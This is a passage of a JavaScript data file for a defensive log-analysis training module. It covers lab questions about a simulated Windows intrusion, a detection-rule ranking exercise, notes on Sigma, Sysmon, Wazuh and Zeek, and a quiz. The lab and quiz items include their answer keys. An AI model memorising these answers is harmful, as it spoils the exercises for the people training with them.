{q:'Which account did the attacker create and make a local administrator on FS-01?',ph:'user name',mode:'ci',ans:['helpdesk2'],ok:'Correct: events 4720 then 4732. Persistence through a new account (T1136) with admin rights.',hint:'search actor=* | table time,host,event,actor,user,member,group,service'},
{q:'What is the full path of the program behind the new service?',ph:'path',mode:'ci',ans:['C:\\ProgramData\\wuh\\wuhelper.exe'],ok:'Correct. A service running from ProgramData with an update-like name is classic persistence (T1543.003). Collect that file for malware analysis (module 19).',hint:'search event=7045 | table time,host,service,image,start_type'},
{q:'Which account cleared the audit log on FS-01?',ph:'user name',mode:'ci',ans:['helpdesk2'],ok:'Correct. Event 1102 is itself evidence (ATT&CK T1685.005, Clear Windows Event Logs). Because logs were forwarded to the SIEM before they were cleared, you still have the full story.',hint:'search event=1102'}]},
{t:'sort',title:'Which detection would have caught it earliest?',intro:'Each rule watches one step of tonight\'s attack.',itemLabel:'Rule',options:['Fires during the spray','Fires after the break-in','Fires only at the end'],items:[
['More than 10 distinct accounts failing from one source IP within 10 minutes',0,'This catches the spray itself, before any account is compromised.'],
['Successful VPN logon from an address that just had many failures',0,'Fires at 03:14:07, the moment the spray succeeds.'],
['New member added to a local Administrators group',1,'Fires at 03:22, after the attacker is already inside.'],
['New service installed from a path under ProgramData or a user folder',1,'Fires at 03:30.'],
['Security audit log cleared',2,'Fires at 03:41, the last step. Valuable, but late.']]}]},
{id:'tools',title:'Tools in depth',nav:'Tools',blocks:[{t:'tools',items:[
{n:'Sigma and sigma-cli',w:'An open, generic signature format for SIEM rules, with a large community rule repository and a converter.',h:'Rules are written once in YAML. sigma-cli, built on pySigma, uses a backend for each SIEM and processing pipelines that map field names, then outputs native queries.',c:['sigma plugin install splunk','sigma convert -t splunk -p sysmon rules/windows/process_creation','sigma match -e Microsoft-Windows-Sysmon%4Operational.evtx rules/windows'],r:'convert prints one query per rule; check the field names match your data before deploying.',sec:'Shared, reviewed detections you can test and version like code.',src:[[SIGMA,'Sigma documentation'],['https://github.com/SigmaHQ/sigma-cli','sigma-cli on GitHub'],['https://github.com/SigmaHQ/sigma','SigmaHQ rule repository']]},
{n:'Sysmon',w:'System Monitor: a Windows service and driver that logs detailed process, network and file activity to the event log.',h:'An XML configuration decides which events are kept. Each process event carries the full command line, parent process, hashes and a process GUID for correlation. It records, but does not analyse or block.',c:['Enable-WindowsOptionalFeature -Online -FeatureName Sysmon','sysmon -i C:\\Sysmon\\sysmonconfig.xml','sysmon -c C:\\Sysmon\\sysmonconfig.xml'],r:'Events appear under Applications and Services Logs > Microsoft > Windows > Sysmon > Operational. Event 1 is process creation.',sec:'The single biggest visibility upgrade for Windows endpoints; the data behind most process-creation Sigma rules.',src:[[SYSMON,'Microsoft Learn: Sysmon'],['https://learn.microsoft.com/windows/security/operating-system-security/sysmon/how-to-enable-sysmon','Enable and configure Sysmon']]},
{n:'Wazuh',w:'An open-source security platform with agents, log analysis, file integrity monitoring and a rule engine.',h:'Agents collect logs and system state from endpoints; the manager decodes and matches them against rules and raises alerts, viewed in a dashboard built on OpenSearch.',c:['/var/ossec/bin/wazuh-logtest','/var/ossec/bin/agent_control -l'],r:'Alerts carry a rule ID, level and description, plus the decoded fields.',sec:'A free way to run a real SIEM and endpoint monitoring at home or in a small organisation.',src:[['https://documentation.wazuh.com/current/index.html','Wazuh documentation']]},
{n:'Zeek',w:'A network security monitor that turns traffic into structured logs.',h:'Instead of alerting on signatures, Zeek writes logs per protocol: conn.log for every connection, dns.log, http.log, ssl.log and more, which a SIEM can search.',c:['zeek -r capture.pcap','cat conn.log | zeek-cut id.orig_h id.resp_h id.resp_p proto service duration'],r:'conn.log is the backbone: who talked to whom, how long and how much.',sec:'Network evidence that does not depend on the endpoint being honest.',src:[['https://docs.zeek.org/en/current/','Zeek documentation']]}
]}]},
{id:'quiz',title:'Check yourself',nav:'Quiz',blocks:[{t:'quiz',qs:[
{q:'Why forward logs off the host quickly?',o:['To save disk space','So an attacker who clears local logs cannot erase the evidence','Because Windows deletes them daily','It makes them encrypted'],a:1,e:'Event 1102 in the lab shows a cleared log; the SIEM copy survived.',s:BPL},
{q:'In a Sigma selection, how are two different fields combined?',o:['OR','AND','XOR','They are ignored'],a:1,e:'Fields in one selection are ANDed; values in a list are ORed unless |all is used.',s:SIGMA},
{q:'Many accounts each fail once from one IP within minutes. What is this?',o:['Brute force against one account','Password spraying','Kerberoasting','Normal behaviour'],a:1,e:'Spraying stays below per-account lockout thresholds.',s:ATT('T1110/003')},
{q:'Which Windows event shows the audit log being cleared?',o:['4624','4720','1102','7045'],a:2,e:'1102 in the Security log.',s:EV(1102)},
{q:'A rule fires on 8 events: 5 attacks and 3 legitimate admin scripts. What is its precision?',o:['37%','63%','83%','100%'],a:1,e:'5 / 8 = 62.5%, about 63%.',s:SIGMA},
{q:'Why is "Office starts PowerShell" a better detection than a malware file hash?',o:['Hashes are secret','Behaviour is harder for attackers to change than a hash','It is faster to compute','Hashes are not logged'],a:1,e:'The Pyramid of Pain: TTPs cost attackers more to change than indicators.',s:ATT('T1204/002')},
{q:'What does logon type 10 mean in event 4624?',o:['Service','Network','RemoteInteractive (Remote Desktop)','Unlock'],a:2,e:'Type 10 is a Remote Desktop logon.',s:EV(4624)}
]}]},
{id:'sources',title:'Sources for this module',nav:'Sources',blocks:[{t:'sources',list:[
[BPL,'ASD\'s ACSC, CISA, NSA, FBI and partners','Best practices for event logging and threat detection (2024)'],[SIGMA,'SigmaHQ','Sigma rules'],[SMOD,'SigmaHQ','Modifiers'],[SCOND,'SigmaHQ','Conditions'],['https://github.com/SigmaHQ/sigma-cli','SigmaHQ','sigma-cli'],
[SYSMON,'Microsoft Learn','Sysmon functionality (built into Windows)'],[EV(4624),'Microsoft Learn','Event 4624 and logon types'],[EV(4625),'Microsoft Learn','Event 4625'],[EV(4720),'Microsoft Learn','Event 4720'],[EV(4732),'Microsoft Learn','Event 4732'],[EV(1102),'Microsoft Learn','Event 1102'],[EV(4688),'Microsoft Learn','Event 4688'],
[ATT('T1110/003'),'MITRE ATT&CK T1110.003','Password Spraying'],[ATT('T1136'),'MITRE ATT&CK T1136','Create Account'],[ATT('T1543/003'),'MITRE ATT&CK T1543.003','Windows Service'],[ATT('T1685/005'),'MITRE ATT&CK T1685.005','Clear Windows Event Logs (moved from T1070.001 in ATT&CK v19)'],[ATT('T1204/002'),'MITRE ATT&CK T1204.002','Malicious File'],
['https://detect-respond.blogspot.com/2013/03/the-pyramid-of-pain.html','David Bianco','The Pyramid of Pain'],['https://documentation.wazuh.com/current/index.html','Wazuh','Documentation'],['https://docs.zeek.org/en/current/','Zeek','Documentation']
]}]}
]});
}
